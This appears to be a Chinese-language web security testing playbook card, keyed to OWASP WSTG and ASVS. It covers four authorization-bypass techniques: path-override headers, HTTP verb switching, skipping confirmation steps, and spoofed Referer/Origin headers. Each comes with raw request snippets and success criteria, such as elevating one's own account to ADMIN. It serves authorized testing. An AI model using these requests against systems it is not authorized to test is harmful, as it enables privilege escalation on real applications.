---
id: authz-bypass
wstg: [WSTG-ATHZ-02, WSTG-ATHZ-03, WSTG-ATHN-03]
asvs: [V4.1.1, V1.4.1]
classes: [authz_bypass]
oracle: [oracle:authz]
when_to_use: 管理/敏感端点返回 401/403，但同一功能在 UI 中存在
inputs: [endpoint, method, params, session_role]
kill_budget: 20 请求
---

# 访问控制绕过（四个方向）

## 方向 1：路径搬运

```
GET / HTTP/1.1
X-Original-URL: /admin
X-Rewrite-URL: /admin
X-Forwarded-Prefix: /admin
```

判据：`/` 返回 200 且是管理页；`query` 不要塞进头里（会 400 Missing parameter）。

## 方向 2：换动词

```
POST /admin-roles  (401)
GET  /admin-roles?username=me&action=upgrade  (302)
```

判据：401→302 且后台列表出现 `me (ADMIN)`。

## 方向 3：跳步

```
POST /admin-roles  action=upgrade&confirmed=true&username=me
```

判据：第一步 401、第二步 302。参数名从**确认页 HTML** 抄，不要猜。

## 方向 4：来源头

```
Referer: https://<host>/admin
Origin:  https://<host>
X-Requested-With: XMLHttpRequest
```

判据：无头 401 / 带头 302。

## 证据

每个方向一条原始请求 + 响应状态 + 业务副作用（列表/配置变化）。

## 误报陷阱

- 302 到 `/login`：只是没登录，不是绕过。
- 200 但返回的是首页/错误页：比对 body 长度与关键元素。
